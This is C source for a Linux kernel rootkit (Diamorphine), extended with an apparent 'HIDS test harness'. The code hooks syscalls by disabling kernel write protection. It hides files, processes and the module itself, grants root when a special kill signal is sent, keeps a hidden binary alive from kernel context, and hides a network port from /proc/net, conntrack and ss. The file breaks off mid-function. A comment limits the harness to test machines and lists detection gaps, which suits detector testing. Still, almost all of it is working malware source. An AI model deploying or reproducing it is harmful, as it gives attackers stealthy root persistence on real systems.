#include <linux/sched.h>
#include <linux/module.h>
#include <linux/kobject.h>
#include <linux/syscalls.h>
#include <linux/dirent.h>
#include <linux/slab.h>
#include <linux/version.h>
#include <linux/kallsyms.h>
#include <linux/mm.h>
#include <linux/vmalloc.h>

#if LINUX_VERSION_CODE < KERNEL_VERSION(4, 13, 0)
#include <asm/uaccess.h>
#endif

#if LINUX_VERSION_CODE >= KERNEL_VERSION(3, 10, 0)
#include <linux/proc_ns.h>
#else
#include <linux/proc_fs.h>
#endif

#if LINUX_VERSION_CODE < KERNEL_VERSION(2, 6, 26)
#include <linux/file.h>
#else
#include <linux/fdtable.h>
#endif

#if LINUX_VERSION_CODE < KERNEL_VERSION(2, 6, 39)
#include <linux/unistd.h>
#endif

#include <linux/kthread.h>
#include <linux/delay.h>
#include <linux/kmod.h>
#include <linux/signal.h>
#include <linux/pid.h>
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4, 11, 0)
#include <linux/sched/signal.h>
#endif

#if (defined(CONFIG_X86) || defined(CONFIG_X86_64)) && defined(CONFIG_INET)
#define DIA_NET_HIDE 1
#include <linux/byteorder/generic.h>
#include <linux/seq_file.h>
#include <linux/inet_diag.h>
#include <linux/sock_diag.h>
#include <net/sock.h>
#include <net/inet_sock.h>
#include <net/inet_timewait_sock.h>
#include <net/tcp_states.h>
#else
#define DIA_NET_HIDE 0
#endif

#include "diamorphine.h"

#ifndef __pa_symbol
#define __pa_symbol(x) __pa(x)
#endif

#ifndef PROC_ROOT_INO
#ifdef PROCFS_ROOT_INO
#define PROC_ROOT_INO PROCFS_ROOT_INO
#else
#define PROC_ROOT_INO 1
#endif
#endif

#if defined(CONFIG_X86) || defined(CONFIG_X86_64)
unsigned long cr0;
#elif defined(CONFIG_ARM64)
static void (*dia_update_mapping_prot)(phys_addr_t phys, unsigned long virt, phys_addr_t size, pgprot_t prot);
static unsigned long start_rodata;
static unsigned long init_begin;
#define section_size init_begin - start_rodata
#ifndef PAGE_KERNEL_RO
#define PAGE_KERNEL_RO __pgprot(pgprot_val(PAGE_KERNEL) | PTE_RDONLY)
#endif
#elif defined(CONFIG_ARM)
#if LINUX_VERSION_CODE < KERNEL_VERSION(5, 13, 0)
static void (*dia_text_rw)(void);
static void (*dia_text_ro)(void);
#endif
#endif
#if defined(CONFIG_ARM) || defined(CONFIG_ARM64)
static void *dia_syscall_alias;
#endif
static unsigned long *__sys_call_table;
/* Writable view of sys_call_table; differs when using a vmap alias. */
static unsigned long *dia_sys_call_table_w;

#if defined(CONFIG_X86) || defined(CONFIG_X86_64)
void *sys_call;
#endif

#if LINUX_VERSION_CODE > KERNEL_VERSION(4, 16, 0) && defined(CONFIG_ARCH_HAS_SYSCALL_WRAPPER)
	typedef long (*t_syscall)(const struct pt_regs *);
	static t_syscall orig_getdents64;
	static t_syscall orig_kill;
#ifdef __NR_getdents
	static t_syscall orig_getdents;
#endif
#else
	typedef asmlinkage long (*orig_getdents64_t)(unsigned int,
		struct linux_dirent64 *, unsigned int);
	typedef asmlinkage long (*orig_kill_t)(pid_t, int);
	orig_getdents64_t orig_getdents64;
	orig_kill_t orig_kill;
#ifdef __NR_getdents
	typedef asmlinkage long (*orig_getdents_t)(unsigned int,
            struct linux_dirent *, unsigned int);
	orig_getdents_t orig_getdents;
#endif
#endif


#ifdef KPROBE_LOOKUP
typedef unsigned long (*kallsyms_lookup_name_t)(const char *name);
// different name to avoid shadowing the real function in kernels that do have
// the symbol.
kallsyms_lookup_name_t kallsyms_lookup_name_ = NULL;
#endif

unsigned long resolve_sym(char *symbol)
{
#ifdef KPROBE_LOOKUP
	if (kallsyms_lookup_name_ == NULL) {
		if (register_kprobe(&kp) < 0 || kp.addr == NULL)
			return 0;
		kallsyms_lookup_name_ = (kallsyms_lookup_name_t) kp.addr;
		unregister_kprobe(&kp);
	}
	return kallsyms_lookup_name_(symbol);
#else
	return kallsyms_lookup_name(symbol);
#endif
}


unsigned long *
get_syscall_table_bf(void)
{
	unsigned long *syscall_table;
#if LINUX_VERSION_CODE <= KERNEL_VERSION(4, 4, 0)
	unsigned long int i;
#if defined(CONFIG_ARM)
	unsigned long low;
#endif
#endif

	/*
	 * KALLSYMS_ALL exposes sys_call_table even on old kernels, where it is
	 * not exported.  Prefer it over the brute-force scan below.
	 */
	syscall_table = (unsigned long *)resolve_sym("sys_call_table");
	if (syscall_table)
		return syscall_table;

#if LINUX_VERSION_CODE <= KERNEL_VERSION(4, 4, 0)
#if defined(CONFIG_ARM)
	/*
	 * On old 32-bit ARM kernels .rodata is placed before .text, so
	 * sys_call_table sits below sys_close and the upward scan can never
	 * find it.  Scan down to _stext as well.
	 */
	low = (unsigned long)resolve_sym("_stext");
	if (low && low < (unsigned long)sys_close) {
		for (i = (unsigned long)sys_close; i >= low;
				i -= sizeof(void *)) {
			syscall_table = (unsigned long *)i;
			if (syscall_table[__NR_close] ==
					(unsigned long)sys_close)
				return syscall_table;
			if (i == low)
				break;
		}
	}
#endif

	for (i = (unsigned long int)sys_close; i < ULONG_MAX;
			i += sizeof(void *)) {
		syscall_table = (unsigned long *)i;

		if (syscall_table[__NR_close] == (unsigned long)sys_close)
			return syscall_table;
	}
#endif
	return NULL;
}

struct task_struct *
find_task(pid_t pid)
{
	struct pid *pid_struct;
	struct task_struct *task;

	if (pid <= 0)
		return NULL;

	/*
	 * Resolve the pid in the caller's pid namespace.  The original
	 * task-list walk compared against task->pid, which holds the
	 * number in the initial namespace and is therefore wrong when
	 * running inside a container with its own PID namespace.
	 */
	rcu_read_lock();
	pid_struct = find_vpid(pid);
	task = pid_struct ? pid_task(pid_struct, PIDTYPE_PID) : NULL;
	rcu_read_unlock();

	return task;
}

int
is_invisible(pid_t pid)
{
	struct task_struct *task;
	if (!pid)
		return 0;
	task = find_task(pid);
	if (!task)
		return 0;
	if (task->flags & PF_INVISIBLE)
		return 1;
	return 0;
}

#if LINUX_VERSION_CODE > KERNEL_VERSION(4, 16, 0) && defined(CONFIG_ARCH_HAS_SYSCALL_WRAPPER)
static long hacked_getdents64(const struct pt_regs *pt_regs) {
#if defined(CONFIG_X86) || defined(CONFIG_X86_64)
#ifdef CONFIG_X86_64
	int fd = (int) pt_regs->di;
	struct linux_dirent * dirent = (struct linux_dirent *) pt_regs->si;
#else
	int fd = (int) pt_regs->bx;
	struct linux_dirent * dirent = (struct linux_dirent *) pt_regs->cx;
#endif
#elif defined(CONFIG_ARM64)
	int fd = (int) pt_regs->regs[0];
	struct linux_dirent * dirent = (struct linux_dirent *) pt_regs->regs[1];
#elif defined(CONFIG_ARM)
	int fd = (int) pt_regs->ARM_r0;
	struct linux_dirent * dirent = (struct linux_dirent *) pt_regs->ARM_r1;
#endif

	int ret = orig_getdents64(pt_regs), err;
#else
asmlinkage long
hacked_getdents64(unsigned int fd, struct linux_dirent64 __user *dirent,
	unsigned int count)
{
	int ret = orig_getdents64(fd, dirent, count), err;
#endif
	unsigned short proc = 0, namelen = 0;
	unsigned long off = 0;
	struct linux_dirent64 *dir, *kdirent, *prev = NULL;
	struct inode *d_inode;

	if (ret <= 0)
		return ret;

	kdirent = kzalloc(ret, GFP_KERNEL);
	if (kdirent == NULL)
		return ret;

	err = copy_from_user(kdirent, dirent, ret);
	if (err)
		goto out;

#if LINUX_VERSION_CODE < KERNEL_VERSION(3, 19, 0)
	d_inode = current->files->fdt->fd[fd]->f_dentry->d_inode;
#else
	d_inode = current->files->fdt->fd[fd]->f_path.dentry->d_inode;
#endif
	if (d_inode->i_ino == PROC_ROOT_INO && !MAJOR(d_inode->i_rdev)
		/*&& MINOR(d_inode->i_rdev) == 1*/)
		proc = 1;

	while (off < ret) {
		dir = (void *)kdirent + off;
        namelen = dir->d_reclen - offsetof(struct linux_dirent64, d_name);
		if ((!proc && namelen >= strlen(MAGIC_PREFIX) &&
		(memcmp(MAGIC_PREFIX, dir->d_name, strlen(MAGIC_PREFIX)) == 0))
		|| (proc &&
		is_invisible(simple_strtoul(dir->d_name, NULL, 10)))) {
			if (dir == kdirent) {
				ret -= dir->d_reclen;
				memmove(dir, (void *)dir + dir->d_reclen, ret);
				continue;
			}
			prev->d_reclen += dir->d_reclen;
		} else
			prev = dir;
		off += dir->d_reclen;
	}
	err = copy_to_user(dirent, kdirent, ret);
	if (err)
		goto out;
out:
	kfree(kdirent);
	return ret;
}

#ifdef __NR_getdents
#if LINUX_VERSION_CODE > KERNEL_VERSION(4, 16, 0) && defined(CONFIG_ARCH_HAS_SYSCALL_WRAPPER)
static long hacked_getdents(const struct pt_regs *pt_regs) {
#if defined(CONFIG_X86) || defined(CONFIG_X86_64)
#ifdef CONFIG_X86_64
	int fd = (int) pt_regs->di;
	struct linux_dirent * dirent = (struct linux_dirent *) pt_regs->si;
#else
	int fd = (int) pt_regs->bx;
	struct linux_dirent * dirent = (struct linux_dirent *) pt_regs->cx;
#endif
#elif defined(CONFIG_ARM64)
	int fd = (int) pt_regs->regs[0];
	struct linux_dirent * dirent = (struct linux_dirent *) pt_regs->regs[1];
#elif defined(CONFIG_ARM)
	int fd = (int) pt_regs->ARM_r0;
	struct linux_dirent * dirent = (struct linux_dirent *) pt_regs->ARM_r1;
#endif
	int ret = orig_getdents(pt_regs), err;
#else
asmlinkage long
hacked_getdents(unsigned int fd, struct linux_dirent __user *dirent,
	unsigned int count)
{
	int ret = orig_getdents(fd, dirent, count), err;
#endif
	unsigned short proc = 0, namelen = 0;
	unsigned long off = 0;
	struct linux_dirent *dir, *kdirent, *prev = NULL;
	struct inode *d_inode;

	if (ret <= 0)
		return ret;

	kdirent = kzalloc(ret, GFP_KERNEL);
	if (kdirent == NULL)
		return ret;

	err = copy_from_user(kdirent, dirent, ret);
	if (err)
		goto out;

#if LINUX_VERSION_CODE < KERNEL_VERSION(3, 19, 0)
	d_inode = current->files->fdt->fd[fd]->f_dentry->d_inode;
#else
	d_inode = current->files->fdt->fd[fd]->f_path.dentry->d_inode;
#endif

	if (d_inode->i_ino == PROC_ROOT_INO && !MAJOR(d_inode->i_rdev)
		/*&& MINOR(d_inode->i_rdev) == 1*/)
		proc = 1;

	while (off < ret) {
		dir = (void *)kdirent + off;
        namelen = dir->d_reclen - offsetof(struct linux_dirent, d_name);
		if ((!proc && namelen >= strlen(MAGIC_PREFIX) &&
		(memcmp(MAGIC_PREFIX, dir->d_name, strlen(MAGIC_PREFIX)) == 0))
		|| (proc &&
		is_invisible(simple_strtoul(dir->d_name, NULL, 10)))) {
			if (dir == kdirent) {
				ret -= dir->d_reclen;
				memmove(dir, (void *)dir + dir->d_reclen, ret);
				continue;
			}
			prev->d_reclen += dir->d_reclen;
		} else
			prev = dir;
		off += dir->d_reclen;
	}
	err = copy_to_user(dirent, kdirent, ret);
	if (err)
		goto out;
out:
	kfree(kdirent);
	return ret;
}
#endif /* __NR_getdents */

void
give_root(void)
{
	#if LINUX_VERSION_CODE < KERNEL_VERSION(2, 6, 29)
		current->uid = current->gid = 0;
		current->euid = current->egid = 0;
		current->suid = current->sgid = 0;
		current->fsuid = current->fsgid = 0;
	#else
		struct cred *newcreds;
		newcreds = prepare_creds();
		if (newcreds == NULL)
			return;
		#if LINUX_VERSION_CODE >= KERNEL_VERSION(3, 5, 0) \
			&& defined(CONFIG_UIDGID_STRICT_TYPE_CHECKS) \
			|| LINUX_VERSION_CODE >= KERNEL_VERSION(3, 14, 0)
			newcreds->uid.val = newcreds->gid.val = 0;
			newcreds->euid.val = newcreds->egid.val = 0;
			newcreds->suid.val = newcreds->sgid.val = 0;
			newcreds->fsuid.val = newcreds->fsgid.val = 0;
		#else
			newcreds->uid = newcreds->gid = 0;
			newcreds->euid = newcreds->egid = 0;
			newcreds->suid = newcreds->sgid = 0;
			newcreds->fsuid = newcreds->fsgid = 0;
		#endif
		commit_creds(newcreds);
	#endif
}

static inline void
tidy(void)
{
	kfree(THIS_MODULE->sect_attrs);
	THIS_MODULE->sect_attrs = NULL;
}

static struct list_head *module_previous;
static short module_hidden = 0;

static void (*dia_sysfs_remove_dir)(struct kobject *kobj);
static int (*dia_sysfs_create_dir_ns)(struct kobject *kobj, const void *ns);

/*
 * Remove only the sysfs directory, not the kobject bookkeeping: the
 * parent/kset stay intact, so kill -63 can recreate the directory and
 * the normal module teardown works on rmmod.  Both symbols are
 * unexported, so resolve them through kallsyms.
 */
static void
module_sysfs_hide(void)
{
	struct kobject *kobj = &THIS_MODULE->mkobj.kobj;

	if (!dia_sysfs_remove_dir)
		dia_sysfs_remove_dir =
			(void *)resolve_sym("sysfs_remove_dir");
	if (dia_sysfs_remove_dir && kobj->sd)
		dia_sysfs_remove_dir(kobj);
}

static void
module_sysfs_show(void)
{
	struct kobject *kobj = &THIS_MODULE->mkobj.kobj;

	if (!dia_sysfs_create_dir_ns)
		dia_sysfs_create_dir_ns =
			(void *)resolve_sym("sysfs_create_dir_ns");
	if (dia_sysfs_create_dir_ns && !kobj->sd)
		dia_sysfs_create_dir_ns(kobj, NULL);
}

void
module_show(void)
{
	list_add(&THIS_MODULE->list, module_previous);
	module_sysfs_show();
	module_hidden = 0;
}

void
module_hide(void)
{
	module_previous = THIS_MODULE->list.prev;
	list_del(&THIS_MODULE->list);
	module_sysfs_hide();
	module_hidden = 1;
}

#if LINUX_VERSION_CODE > KERNEL_VERSION(4, 16, 0) && defined(CONFIG_ARCH_HAS_SYSCALL_WRAPPER)
long
hacked_kill(const struct pt_regs *pt_regs)
{
#if defined(CONFIG_X86) || defined(CONFIG_X86_64)
#ifdef CONFIG_X86_64
	pid_t pid = (pid_t) pt_regs->di;
	int sig = (int) pt_regs->si;
#else
	pid_t pid = (pid_t) pt_regs->bx;
	int sig = (int) pt_regs->cx;
#endif
#elif defined(CONFIG_ARM64)
	pid_t pid = (pid_t) pt_regs->regs[0];
	int sig = (int) pt_regs->regs[1];
#elif defined(CONFIG_ARM)
	pid_t pid = (pid_t) pt_regs->ARM_r0;
	int sig = (int) pt_regs->ARM_r1;
#endif
#else
asmlinkage long
hacked_kill(pid_t pid, int sig)
{
#endif
	struct task_struct *task;
	switch (sig) {
		case SIGINVIS:
			if ((task = find_task(pid)) == NULL)
				return -ESRCH;
			task->flags ^= PF_INVISIBLE;
			break;
		case SIGSUPER:
			give_root();
			break;
		case SIGMODINVIS:
			if (module_hidden) module_show();
			else module_hide();
			break;
		default:
#if LINUX_VERSION_CODE > KERNEL_VERSION(4, 16, 0) && defined(CONFIG_ARCH_HAS_SYSCALL_WRAPPER)
			return orig_kill(pt_regs);
#else
			return orig_kill(pid, sig);
#endif
	}
	return 0;
}

#if LINUX_VERSION_CODE > KERNEL_VERSION(4, 16, 0)
static inline void
write_cr0_forced(unsigned long val)
{
	unsigned long __force_order;

	asm volatile(
		"mov %0, %%cr0"
		: "+r"(val), "+m"(__force_order));
}
#endif

#if defined(CONFIG_ARM) || defined(CONFIG_ARM64)
/*
 * Older ARM64 kernels have no update_mapping_prot(), and ARM32 >= 5.13
 * removed set_kernel_text_rw()/set_kernel_text_ro().  In both cases the
 * kernel-image mapping of sys_call_table is read-only, while set_memory_rw()
 * only accepts module/vmalloc addresses.  Map the backing physical pages
 * through vmalloc to get a temporary writable alias.
 */
static int
dia_map_syscall_table_alias(void)
{
	unsigned long phys = __pa_symbol((unsigned long)__sys_call_table);
	struct page *pages[2];

	pages[0] = pfn_to_page(phys >> PAGE_SHIFT);
	pages[1] = pfn_to_page((phys >> PAGE_SHIFT) + 1);

	dia_syscall_alias = vmap(pages, 2, VM_MAP, PAGE_KERNEL);
	dia_sys_call_table_w = __sys_call_table;
	if (!dia_syscall_alias)
		return -ENOMEM;

	dia_sys_call_table_w = (unsigned long *)((unsigned long)dia_syscall_alias +
			(phys & ~PAGE_MASK));
	return 0;
}

static void
dia_unmap_syscall_table_alias(void)
{
	if (dia_syscall_alias) {
		vunmap(dia_syscall_alias);
		dia_syscall_alias = NULL;
	}
	dia_sys_call_table_w = __sys_call_table;
}
#endif

static inline void
protect_memory(void)
{
#if defined(CONFIG_X86) || defined(CONFIG_X86_64)
#if LINUX_VERSION_CODE > KERNEL_VERSION(4, 16, 0)
	write_cr0_forced(cr0);
#else
	write_cr0(cr0);
#endif
#elif defined(CONFIG_ARM64)
	if (dia_update_mapping_prot && start_rodata && init_begin) {
		dia_update_mapping_prot(__pa_symbol(start_rodata),
				(unsigned long)start_rodata,
				section_size, PAGE_KERNEL_RO);
	} else if (dia_syscall_alias) {
		dia_unmap_syscall_table_alias();
	}
#elif defined(CONFIG_ARM)
#if LINUX_VERSION_CODE < KERNEL_VERSION(5, 13, 0)
	if (dia_text_ro)
		dia_text_ro();
#else
	dia_unmap_syscall_table_alias();
#endif
#endif
}

static inline void
unprotect_memory(void)
{
#if defined(CONFIG_X86) || defined(CONFIG_X86_64)
#if LINUX_VERSION_CODE > KERNEL_VERSION(4, 16, 0)
	write_cr0_forced(cr0 & ~0x00010000);
#else
	write_cr0(cr0 & ~0x00010000);
#endif
#elif defined(CONFIG_ARM64)
	if (dia_update_mapping_prot && start_rodata && init_begin) {
		dia_update_mapping_prot(__pa_symbol(start_rodata),
				(unsigned long)start_rodata,
				section_size, PAGE_KERNEL);
		dia_sys_call_table_w = __sys_call_table;
	} else {
		/*
		 * Pre-4.14 arm64 has no update_mapping_prot(), and
		 * set_memory_rw() refuses kernel-image addresses.  Map the
		 * physical pages through vmalloc to get a writable alias.
		 */
		dia_map_syscall_table_alias();
	}
#elif defined(CONFIG_ARM)
#if LINUX_VERSION_CODE < KERNEL_VERSION(5, 13, 0)
	if (dia_text_rw)
		dia_text_rw();
#else
	/*
	 * 5.13 removed set_kernel_text_rw()/set_kernel_text_ro(), and
	 * set_memory_rw() refuses kernel-image addresses, so patch the
	 * table through a writable vmalloc alias of its physical pages.
	 */
	dia_map_syscall_table_alias();
#endif
#endif
}

/*
 * ------------------------- HIDS test harness -------------------------
 *
 * target_path is spawned from kernel context and kept alive: the guard
 * thread re-spawns it whenever no task whose comm matches target_comm
 * exists.  The guarded task, TCP/UDP entries in /proc/net using
 * hide_port, and this module itself are hidden with the same primitives
 * the rootkit already uses.
 *
 * Test machines only:
 *   insmod diamorphine.ko target_path=/opt/hids-test/sample \
 *          target_comm=sample hide_port=4444
 *
 * Known gaps (useful as detection signals):
 *   - /sys/module/diamorphine/ still exists while /proc/modules does not
 *   - module parameters expose target_path/target_comm
 *   - 'ss' uses sock_diag and is not filtered by the /proc/net hooks
 *   - the guarded task's parent is kthreadd (PID 2)
 */

static char *target_path;
module_param(target_path, charp, 0400);
MODULE_PARM_DESC(target_path,
	"Absolute path of the binary to spawn and keep alive");

static char *target_comm = "hids-test";
module_param(target_comm, charp, 0400);
MODULE_PARM_DESC(target_comm,
	"Process names to guard and hide (comma separated, 15 chars max each)");

static int hide_port = 4444;
module_param(hide_port, int, 0400);
MODULE_PARM_DESC(hide_port,
	"TCP/UDP port hidden from /proc/net and sock_diag (0 = disabled)");

static unsigned int guard_interval_ms = 1000;
module_param(guard_interval_ms, uint, 0400);
MODULE_PARM_DESC(guard_interval_ms,
	"Guard thread polling interval in milliseconds");

static bool kill_on_unload = true;
module_param(kill_on_unload, bool, 0400);
MODULE_PARM_DESC(kill_on_unload,
	"Kill the guarded binary when the module is unloaded");

static bool verbose;
module_param(verbose, bool, 0400);
MODULE_PARM_DESC(verbose,
	"Print diagnostics to dmesg (default 0 = silent)");

#define dia_info(fmt, ...) \
	do { if (verbose) pr_info(fmt, ##__VA_ARGS__); } while (0)
#define dia_err_ratelimited(fmt, ...) \
	do { if (verbose) pr_err_ratelimited(fmt, ##__VA_ARGS__); } while (0)

static struct task_struct *dia_guard_task;

static bool
dia_comm_matches(const struct task_struct *task)
{
	const char *name = target_comm;

	if (!name)
		return false;

	/* target_comm is a comma-separated list of exact process names. */
	while (*name) {
		const char *end = name;
		size_t len;

		while (*end && *end != ',')
			end++;
		len = end - name;
		if (len && len < TASK_COMM_LEN &&
		    strncmp(task->comm, name, len) == 0 &&
		    task->comm[len] == '\0')
			return true;
		if (!*end)
			break;
		name = end + 1;
	}

	return false;
}

static int
dia_hide_matching_tasks(void)
{
	struct task_struct *task;
	int found = 0;

	rcu_read_lock();
	for_each_process(task) {
		if (!dia_comm_matches(task))
			continue;
		found++;
		if (!(task->flags & PF_INVISIBLE))
			task->flags |= PF_INVISIBLE;
	}
	rcu_read_unlock();

	return found;
}

static void
dia_kill_matching_tasks(void)
{
	struct task_struct *task;

	rcu_read_lock();
	for_each_process(task) {
		if (!dia_comm_matches(task) || task->exit_state)
			continue;
		send_sig(SIGKILL, task, 1);
	}
	rcu_read_unlock();
}

static void
dia_unhide_matching_tasks(void)
{
	struct task_struct *task;

	rcu_read_lock();
	for_each_process(task) {
		if (dia_comm_matches(task))
			task->flags &= ~PF_INVISIBLE;
	}
	rcu_read_unlock();
}

static int
dia_spawn_target(void)
{
	static char *envp[] = {
		(char *)"HOME=/",
		(char *)"PATH=/sbin:/bin:/usr/sbin:/usr/bin",
		NULL
	};
	char *argv[2];

	if (!target_path || target_path[0] != '/')
		return -EINVAL;

	argv[0] = target_path;
	argv[1] = NULL;

	return call_usermodehelper(target_path, argv, envp, UMH_WAIT_EXEC);
}

static int
dia_guard_fn(void *data)
{
	current->flags |= PF_INVISIBLE;

	while (!kthread_should_stop()) {
		if (!dia_hide_matching_tasks()) {
			int ret = dia_spawn_target();

			if (ret)
				dia_err_ratelimited("diamorphine: spawn %s failed: %d\n",
						   target_path, ret);
			else {
				dia_info("diamorphine: spawned %s\n",
						    target_path);
				/* Close the exec -> scan visibility window. */
				dia_hide_matching_tasks();
			}
		}
		msleep_interruptible(guard_interval_ms);
	}

	return 0;
}

#if DIA_NET_HIDE

static struct seq_operations *dia_tcp4_seq_ops;
static struct seq_operations *dia_tcp6_seq_ops;
static struct seq_operations *dia_udp_seq_ops;
static struct seq_operations *dia_udp6_seq_ops;

static int (*dia_orig_tcp4_show)(struct seq_file *m, void *v);
static int (*dia_orig_tcp6_show)(struct seq_file *m, void *v);
static int (*dia_orig_udp_show)(struct seq_file *m, void *v);
static int (*dia_orig_udp6_show)(struct seq_file *m, void *v);

static bool
dia_should_hide_sock(void *v)
{
	struct sock *sk;
	__be16 sport, dport;

	if (!hide_port || !v || v == SEQ_START_TOKEN)
		return false;

	sk = (struct sock *)v;
	dport = inet_sk(sk)->inet_dport;
	/*
	 * TCP timewait entries are inet_timewait_sock, whose inet_sport
	 * offset differs; use tw_sport for them.
	 */
	if (sk->sk_state == TCP_TIME_WAIT)
		sport = inet_twsk(sk)->tw_sport;
	else
		sport = inet_sk(sk)->inet_sport;

	return be16_to_cpu(sport) == (u16)hide_port ||
	       be16_to_cpu(dport) == (u16)hide_port;
}

static int
dia_tcp4_show(struct seq_file *m, void *v)
{
	if (dia_should_hide_sock(v))
		return 0;
	return dia_orig_tcp4_show(m, v);
}

static int
dia_tcp6_show(struct seq_file *m, void *v)
{
	if (dia_should_hide_sock(v))
		return 0;
	return dia_orig_tcp6_show(m, v);
}

static int
dia_udp_show(struct seq_file *m, void *v)
{
	if (dia_should_hide_sock(v))
		return 0;
	return dia_orig_udp_show(m, v);
}

static int
dia_udp6_show(struct seq_file *m, void *v)
{
	if (dia_should_hide_sock(v))
		return 0;
	return dia_orig_udp6_show(m, v);
}

static struct seq_operations *dia_ct_seq_ops;
static int (*dia_orig_ct_show)(struct seq_file *m, void *v);

/*
 * nf_conntrack's /proc/net/nf_conntrack show callback writes one line
 * per conntrack.  Run the original and drop the line if it mentions
 * hide_port, covering SYN_SENT/ESTABLISHED/TIME_WAIT etc.
 */
static bool
dia_slice_has_port(const char *buf, size_t len, unsigned int port)
{
	char sport[24], dport[24];
	size_t sl, dl, i;

	sl = scnprintf(sport, sizeof(sport), "sport=%u", port);
	dl = scnprintf(dport, sizeof(dport), "dport=%u", port);

	for (i = 0; i + sl <= len; i++) {
		if (memcmp(buf + i, sport, sl))
			continue;
		if (i + sl == len || buf[i + sl] == ' ' ||
		    buf[i + sl] == '\t' || buf[i + sl] == '\n' ||
		    buf[i + sl] == '\0')
			return true;
	}
	for (i = 0; i + dl <= len; i++) {
		if (memcmp(buf + i, dport, dl))
			continue;
		if (i + dl == len || buf[i + dl] == ' ' ||
		    buf[i + dl] == '\t' || buf[i + dl] == '\n' ||
		    buf[i + dl] == '\0')
			return true;
	}
	return false;
}

static int
dia_ct_show(struct seq_file *m, void *v)
{
	size_t before;
	int ret;

	if (!hide_port || !m)
		return dia_orig_ct_show(m, v);

	before = m->count;
	ret = dia_orig_ct_show(m, v);
	if (m->count > before && m->buf &&
	    dia_slice_has_port(m->buf + before, m->count - before,
			       (unsigned int)hide_port))
		m->count = before;

	return ret;
}

static bool
dia_seq_ops_hooked(struct seq_operations *ops)
{
	return ops == dia_tcp4_seq_ops || ops == dia_tcp6_seq_ops ||
	       ops == dia_udp_seq_ops || ops == dia_udp6_seq_ops ||
	       ops == dia_ct_seq_ops;
}

static void
dia_hook_seq_ops(const char *symbol, struct seq_operations **slot,
		 int (**orig)(struct seq_file *, void *),
		 int (*hacked)(struct seq_file *, void *))
{
	struct seq_operations *ops;

	if (*slot)
		return;

	ops = (struct seq_operations *)resolve_sym((char *)symbol);
	if (!ops) {
		dia_info("diamorphine: %s not found (CONFIG_KALLSYMS_ALL?)\n",
			symbol);
		return;
	}
	if (dia_seq_ops_hooked(ops))
		return;

	*orig = ops->show;
	unprotect_memory();
	ops->show = hacked;
	protect_memory();
	*slot = ops;

	dia_info("diamorphine: filtering port %d from %s\n", hide_port, symbol);
}

/*
 * NETLINK_SOCK_DIAG filtering: `ss` does not read /proc/net, it dumps
 * sockets through the per-protocol inet_diag handlers.  Wrap the
 * handler's ->dump callback and drop matching SOCK_DIAG_BY_FAMILY
 * messages from the skb after the original dump ran.
 */

static struct inet_diag_handler *dia_tcp_diag_handler;
static struct inet_diag_handler *dia_udp_diag_handler;
static struct inet_diag_handler *dia_raw_diag_handler;

static void (*dia_orig_tcp_diag_dump)(struct sk_buff *,
				      struct netlink_callback *,
				      const struct inet_diag_req_v2 *);
static void (*dia_orig_udp_diag_dump)(struct sk_buff *,
				      struct netlink_callback *,
				      const struct inet_diag_req_v2 *);
static void (*dia_orig_raw_diag_dump)(struct sk_buff *,
				      struct netlink_callback *,
				      const struct inet_diag_req_v2 *);

static struct module *dia_tcp_diag_module;
static struct module *dia_udp_diag_module;
static struct module *dia_raw_diag_module;

static bool dia_diag_work_initialized;

static void
dia_scrub_diag_skb(struct sk_buff *skb)
{
	struct nlmsghdr *nlh;
	int remaining;

	if (!hide_port || !skb || !skb->data || skb->len < sizeof(*nlh))
		return;

	nlh = (struct nlmsghdr *)skb->data;
	remaining = skb->len;
	while (nlmsg_ok(nlh, remaining)) {
		unsigned int mlen = NLMSG_ALIGN(nlh->nlmsg_len);

		if (mlen > (unsigned int)remaining)
			break;

		if (nlh->nlmsg_type == SOCK_DIAG_BY_FAMILY &&
		    nlh->nlmsg_len >= NLMSG_LENGTH(sizeof(struct inet_diag_msg))) {
			struct inet_diag_msg *msg = NLMSG_DATA(nlh);

			if (be16_to_cpu(msg->id.idiag_sport) == (u16)hide_port ||
			    be16_to_cpu(msg->id.idiag_dport) == (u16)hide_port) {
				memmove(nlh, (char *)nlh + mlen,
					remaining - mlen);
				skb_trim(skb, skb->len - mlen);
				remaining -= mlen;
				continue;
			}
		}
		nlh = nlmsg_next(nlh, &remaining);
	}
}

static void
dia_tcp_diag_dump(struct sk_buff *skb, struct netlink_callback *cb,
		  const struct inet_diag_req_v2 *r)
{
	dia_orig_tcp_diag_dump(skb, cb, r);
	dia_scrub_diag_skb(skb);
}

static void
dia_udp_diag_dump(struct sk_buff *skb, struct netlink_callback *cb,
		  const struct inet_diag_req_v2 *r)
{
	dia_orig_udp_diag_dump(skb, cb, r);
	dia_scrub_diag_skb(skb);
}

static void
dia_raw_diag_dump(struct sk_buff *skb, struct netlink_callback *cb,
		  const struct inet_diag_req_v2 *r)
{
	dia_orig_raw_diag_dump(skb, cb, r);
	dia_scrub_diag_skb(skb);
}

static bool
dia_hook_diag(const char *symbol, struct inet_diag_handler **slot,
	      void (**orig)(struct sk_buff *, struct netlink_callback *,
			    const struct inet_diag_req_v2 *),
	      void (*hacked)(struct sk_buff *, struct netlink_callback *,
			     const struct inet_diag_req_v2 *),
	      struct module **owner_slot)
{
	struct inet_diag_handler *handler;
	struct module *owner;

	if (*slot)
		return true;

	handler = (struct inet_diag_handler *)resolve_sym((char *)symbol);
	if (!handler)
		return false;

	owner = handler->owner;
	if (!try_module_get(owner))
		return false;

	*orig = handler->dump;
	unprotect_memory();
	handler->dump = hacked;
	protect_memory();

	*slot = handler;
	*owner_slot = owner;

	dia_info("diamorphine: hiding port %d from %s\n", hide_port, symbol);
	return true;
}

static struct delayed_work dia_diag_work;

static void
dia_diag_work_fn(struct work_struct *work)
{
	bool tcp, udp, raw;

	if (!hide_port)
		return;

	tcp = dia_hook_diag("tcp_diag_handler", &dia_tcp_diag_handler,
			    &dia_orig_tcp_diag_dump, dia_tcp_diag_dump,
			    &dia_tcp_diag_module);
	udp = dia_hook_diag("udp_diag_handler", &dia_udp_diag_handler,
			    &dia_orig_udp_diag_dump, dia_udp_diag_dump,
			    &dia_udp_diag_module);
	raw = dia_hook_diag("raw_diag_handler", &dia_raw_diag_handler,
			    &dia_orig_raw_diag_dump, dia_raw_diag_dump,
			    &dia_raw_diag_module);

	if (!dia_ct_seq_ops)
		dia_hook_seq_ops("ct_seq_ops", &dia_ct_seq_ops,
				 &dia_orig_ct_show, dia_ct_show);

	if (!(tcp && udp && raw) || !dia_ct_seq_ops)
		schedule_delayed_work(&dia_diag_work, msecs_to_jiffies(5000));
}

static void
dia_diag_hide_init(void)
{
